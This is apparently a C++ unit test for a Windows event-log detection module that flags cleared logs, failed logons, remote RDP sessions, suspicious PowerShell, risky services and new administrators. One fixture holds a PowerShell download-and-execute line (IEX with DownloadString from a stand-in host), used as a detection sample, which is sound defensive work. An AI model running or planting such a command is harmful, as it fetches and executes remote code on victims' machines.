// Event-log rules, fed with events in the XML that Windows renders (EvtRender), including an Arabic Windows whose
// group and message texts are Arabic: the rules read the named fields only.
#include "lang.h"
#include "horus/events.h"

#include <cstdio>
#include <string>

static int failed = 0, passed = 0;
#define CHECK(cond) do { if (cond) ++passed; else { ++failed; std::printf("FAIL %s:%d  %s\n", __FILE__, __LINE__, #cond); } } while (0)

using namespace horus;
using events::Event;

static const char* kSys = "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><Provider Name='X'/>";

static std::string ev(int id, const std::string& time, const std::string& body) {
    return std::string(kSys) + "<EventID>" + std::to_string(id) + "</EventID><Version>0</Version><Level>4</Level><TimeCreated SystemTime='" + time +
           "'/><Channel>Security</Channel><Computer>PC</Computer></System>" + body + "</Event>";
}

int main() {
    // parsing
    auto cleared = events::fromXml(ev(1102, "2026-12-10T08:15:30.1234567Z",
        "<UserData><LogFileCleared xmlns='http://manifests.microsoft.com/win/2004/08/windows/eventlog'><SubjectUserSid>S-1-5-21-1</SubjectUserSid>"
        "<SubjectUserName>ahmed</SubjectUserName><SubjectDomainName>PC</SubjectDomainName><SubjectLogonId>0x3e7</SubjectLogonId></LogFileCleared></UserData>"), "Security");
    CHECK(cleared.id == 1102 && cleared.time == "2026-12-10T08:15:30.1234567Z" && cleared.data["SubjectUserName"] == "ahmed");
    auto sys104 = events::fromXml(ev(104, "2026-12-11T09:00:00.0Z",
        "<UserData><LogFileCleared xmlns='x'><SubjectUserName>ahmed</SubjectUserName><SubjectDomainName>PC</SubjectDomainName>"
        "<Channel>Windows PowerShell</Channel><BackupPath></BackupPath></LogFileCleared></UserData>"), "System");
    CHECK(sys104.data["Channel"] == "Windows PowerShell");
    auto ps = events::fromXml(ev(4104, "2026-12-12T10:00:00.0Z",
        "<EventData><Data Name='MessageNumber'>1</Data><Data Name='MessageTotal'>1</Data><Data Name='ScriptBlockText'>"
        "IEX (New-Object Net.WebClient).DownloadString(&apos;http://x.example/a&apos;) &amp; echo &lt;done&gt;</Data><Data Name='ScriptBlockId'>{1}</Data></EventData>"), "PowerShell");
    CHECK(ps.data["ScriptBlockText"] == "IEX (New-Object Net.WebClient).DownloadString('http://x.example/a') & echo <done>");
    auto rdp = events::fromXml(ev(21, "2026-12-13T02:10:00.0Z",
        "<UserData><EventXML xmlns='Event_NS'><User>PC\\ahmed</User><SessionID>2</SessionID><Address>41.33.12.5</Address></EventXML></UserData>"), "RDP");
    CHECK(rdp.data["Address"] == "41.33.12.5" && rdp.data["User"] == "PC\\ahmed");
    auto rdpLocal = events::fromXml(ev(25, "2026-12-13T02:11:00.0Z",
        "<UserData><EventXML xmlns='Event_NS'><User>PC\\ahmed</User><SessionID>1</SessionID><Address>LOCAL</Address></EventXML></UserData>"), "RDP");
    auto fail = events::fromXml(ev(4625, "2026-12-14T00:00:00.0Z",
        "<EventData><Data Name='TargetUserName'>administrator</Data><Data Name='LogonType'>3</Data><Data Name='IpAddress'>185.220.101.4</Data></EventData>"), "Security");
    auto failLocal = events::fromXml(ev(4625, "2026-12-14T00:00:01.0Z",
        "<EventData><Data Name='TargetUserName'>x</Data><Data Name='IpAddress'>-</Data></EventData>"), "Security");
    auto svc = events::fromXml(ev(7045, "2026-12-15T00:00:00.0Z",
        "<EventData><Data Name='ServiceName'>updsvc</Data><Data Name='ImagePath'>C:\\Users\\ahmed\\AppData\\Local\\Temp\\u.exe</Data>"
        "<Data Name='ServiceType'>user mode service</Data></EventData>"), "System");
    auto svcOk = events::fromXml(ev(7045, "2026-12-15T00:00:00.0Z",
        "<EventData><Data Name='ServiceName'>vendor</Data><Data Name='ImagePath'>\"C:\\Program Files\\Vendor\\svc.exe\"</Data></EventData>"), "System");
    // Arabic Windows: the group is called المسؤولون, the SID is the same everywhere
    auto addAdmin = events::fromXml(ev(4732, "2026-12-16T00:00:00.0Z",
        "<EventData><Data Name='MemberName'>-</Data><Data Name='MemberSid'>S-1-5-21-9-1010</Data><Data Name='TargetUserName'>المسؤولون</Data>"
        "<Data Name='TargetDomainName'>Builtin</Data><Data Name='TargetSid'>S-1-5-32-544</Data><Data Name='SubjectUserName'>ahmed</Data></EventData>"), "Security");
    CHECK(addAdmin.data["TargetUserName"] == "المسؤولون");
    auto addUsers = events::fromXml(ev(4732, "2026-12-16T00:00:00.0Z",
        "<EventData><Data Name='MemberSid'>S-1-5-21-9-1011</Data><Data Name='TargetSid'>S-1-5-32-545</Data></EventData>"), "Security");
    auto created = events::fromXml(ev(4720, "2026-12-16T00:00:00.0Z",
        "<EventData><Data Name='TargetUserName'>support</Data><Data Name='SubjectUserName'>ahmed</Data></EventData>"), "Security");

    // a quiet machine: nothing
    events::Logs quiet;
    quiet.failedLogons = 19;
    quiet.failedSample = {failLocal};
    quiet.rdp = {rdpLocal};
    quiet.newServices = {svcOk};
    quiet.accounts = {addUsers};
    quiet.scriptBlocks = {events::fromXml(ev(4104, "2026-12-12T10:00:00.0Z", "<EventData><Data Name='ScriptBlockText'>Get-Process | Sort-Object CPU</Data></EventData>"), "PowerShell")};
    CHECK(events::check(quiet).empty());

    events::Logs bad = quiet;
    bad.cleared = {cleared, sys104};
    bad.failedLogons = 120;
    bad.failedSample = {fail, failLocal};
    bad.rdp = {rdp, rdpLocal};
    bad.scriptBlocks.push_back(ps);
    // a block saying "Horus" is still judged by what it does (v0.7 skipped it)
    bad.scriptBlocks.push_back(events::fromXml(ev(4104, "2026-12-12T11:00:00.0Z",
        "<EventData><Data Name='ScriptBlockText'># Horus\n[Convert]::FromBase64String('aGk=')</Data></EventData>"), "PowerShell"));
    bad.newServices = {svc, svcOk};
    bad.accounts = {created, addAdmin, addUsers};
    auto f = events::check(bad);
    CHECK(threeLanguages(f));
    std::string keys;
    for (const auto& x : f) keys += x.key + ":" + std::to_string(static_cast<int>(x.sev)) + (x.ioc ? "!" : "") + "|";
    CHECK(keys == "logs-cleared:3!|failed-logons:2|rdp-remote-logons:2!|suspicious-powershell:2!|new-services-writable:0|new-admins:2|");
    if (f.size() == 6) {
        CHECK(f[0].evidence.size() == 2 && f[0].evidence[1].find("log: Windows PowerShell") != std::string::npos);
        CHECK(f[1].evidence[1] == "Source IP: 185.220.101.4" && f[1].evidence.size() == 3);
        CHECK(f[2].evidence.size() == 1 && f[2].evidence[0].find("41.33.12.5") != std::string::npos);
        CHECK(f[3].title.eg.rfind("2 ", 0) == 0 && f[3].title.en.rfind("2 suspicious PowerShell", 0) == 0);
        CHECK(f[4].evidence.size() == 1 && f[4].evidence[0].find("updsvc") != std::string::npos);
        CHECK(f[5].evidence.size() == 2 && f[5].evidence[0].find("S-1-5-21-9-1010") != std::string::npos);
    }
    events::Logs medFail; medFail.failedLogons = 20;
    CHECK(events::check(medFail).size() == 1 && events::check(medFail)[0].sev == Sev::Med);
    events::Logs onlyCreated; onlyCreated.accounts = {created};
    CHECK(events::check(onlyCreated).size() == 1 && events::check(onlyCreated)[0].key == "new-accounts");
    CHECK(threeLanguages(events::check(onlyCreated)));

    std::printf("%d passed, %d failed\n", passed, failed);
    return failed ? 1 : 0;
}
